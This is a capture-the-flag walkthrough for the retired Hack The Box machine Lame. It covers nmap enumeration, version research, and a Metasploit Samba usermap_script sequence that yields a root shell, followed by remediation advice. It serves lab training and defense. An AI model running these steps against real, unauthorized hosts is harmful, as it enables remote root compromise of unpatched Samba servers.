> [!NOTE]
> **Machine notes.** Credentials and flags are redacted; output is illustrative.
> Lame is retired; complete it on Hack The Box for the real values.

## Know — Foundations and terminology

Lame is a retired easy Linux box that exposes several old services. The intended path is to enumerate versions, match them to known vulnerabilities and choose the cleanest exploit, commonly a Samba flaw. Its value is in the decision tree: multiple services look promising, but only one gives a reliable privileged shell. The machine teaches enumeration order and version research.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Samba** | An open-source implementation of SMB for Linux and Unix, usually on ports 139 and 445. |
| **CVE** | A unique identifier for a publicly disclosed vulnerability. |
| **Version research** | Matching a detected service version with advisories and exploit databases. |
| **searchsploit** | A local Exploit-DB search tool. |
| **Anonymous/guest access** | Access without valid credentials. |
| **Server Message Block** | The file-sharing protocol Samba implements. |

### Executive summary

Lame is an old easy Linux machine. Modern tooling makes it quick, which is exactly
why it is useful: the box rewards enumeration order and version research rather
than exploitation skill.

The decision is which of several exposed services is the intended path.

### Machine information

| Field | Value |
| --- | --- |
| Platform | Hack The Box |
| Machine | Lame |
| Difficulty | Easy (retired) |
| Operating system | Linux |
| Category | Service enumeration |
| Skills | Version research, exploit selection, shell stabilisation |

### Objectives

- Enumerate exposed services and identify versions precisely.
- Research candidate vulnerabilities and choose the least disruptive path.
- Obtain a shell and stabilise it.
- Record why the chosen service was the intended one.

### Tools used

| Tool | Purpose |
| --- | --- |
| `nmap` | Service and version detection |
| `searchsploit` | Public exploit lookup |
| Metasploit | Exploitation framework |
| `netcat` | Shell handling |

## Understand — How it works under the hood

Nmap identifies open ports and service versions. A version such as an old Samba release maps to known critical issues, including remote command execution. Exploit code may exist in Metasploit or as a standalone script. Success depends on confirming the version, target architecture and prerequisites. The shell may already be root because the service runs as root. This box is old; in real assessments you would verify whether the vulnerable service is reachable and patched rather than trusting a version string.

### How it works, step by step

1. **Scan.** Run a full TCP scan with version detection and save output.
2. **Research.** Look up each version in Exploit-DB and vendor advisories.
3. **Select.** Choose an exploit whose prerequisites match the observed service and platform.
4. **Exploit.** Run the module or script against the lab IP and obtain a shell.
5. **Confirm and document.** Check id, read flags and record the service, CVE and fix.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Initial reconnaissance

```bash
nmap -Pn -sV -sC -p- <machine-ip> -oN nmap-lame.txt
```

Expect FTP, SSH, SMB and possibly other services. Versions matter more than port
numbers here: old Samba and old FTP daemons are the candidates.

### Enumeration

```bash
nmap -Pn -sV --script "ftp-anon,smb-os-discovery" -p 21,139,445 <machine-ip>
```

```bash
smbclient -L //<machine-ip>/ -N
```

Record:

| Service | Version | Candidate issue |
| --- | --- | --- |
| FTP | Old daemon | Known backdoor class |
| SMB | Samba 3.x | Known remote command execution |
| SSH | Modern | Not the path |

### Vulnerability identification

Two public issues apply to the era of this machine:

1. A backdoored FTP daemon that executes a command on a specific trigger.
2. A Samba version with a remote command execution flaw.

Both are documented. Choose one, confirm the version, and note why the other is a
fallback. "It worked" is not an explanation if the version did not match.

### Exploitation

Using the framework for the SMB path:

```text
msf6 > use exploit/multi/samba/usermap_script
msf6 > set RHOSTS <machine-ip>
msf6 > set LHOST <your-vpn-ip>
msf6 > run
```

The resulting session runs as root on this machine because the vulnerable service
runs as root. Verify:

```text
id
```

For the FTP path, the trigger is a command sequence rather than a payload. Either
way, record the exact version string that justified the choice.

### Privilege escalation

Not required: the vulnerable daemon runs with high privilege. Confirm the context
rather than assuming:

```bash
id
sudo -l
```

If a shell arrives as a low-privilege user, the standard Linux checks apply
(`sudo -l`, SUID binaries, cron, capabilities).

### Flags and completion evidence

Flags are redacted. Record the version strings, the exploit module used, and the
resulting `id` output.

## Master — Advanced edge cases, chaining and defense

Experienced testers compare exploit reliability and impact before running anything. They know Samba vulnerabilities differ by version and configuration; a version match is a lead, not proof. They verify with smbclient or the Metasploit check where possible. They understand that a root service means immediate root and that the real remediation is patching or disabling SMB exposure. They also document false leads so their notes show why the chosen path was better than the others.

### Defense and remediation

- Patch Samba and other internet-facing services promptly; remove end-of-life software.
- Restrict SMB ports to trusted networks and disable unnecessary file sharing.
- Monitor for exploit signatures and unexpected root-level child processes.

### Common beginner mistakes

- Firing every exploit for every open port without checking versions.
- Assuming a shell is root without running id.
- Using an exploit that crashes the target when a safer module exists.
- Ignoring version-specific prerequisites and reporting a failed exploit as patched.

### Lessons learned

- Version accuracy is the core skill on legacy boxes.
- Multiple viable paths should be ranked, not chosen at random.
- A daemon running as root turns a service bug into full compromise.
- Retired machines are still useful for practising enumeration order.

### Mitigation and remediation

| Issue | Control |
| --- | --- |
| Unpatched Samba | Patch; remove SMBv1-era configurations |
| Backdoored software | Verify supply chain; use signed packages |
| Services running as root | Drop privileges in service configuration |
| Legacy protocols exposed | Restrict at the firewall |

### References

- Hack The Box — Lame.
- Samba security advisories.
- MITRE ATT&CK — Exploitation of Remote Services.
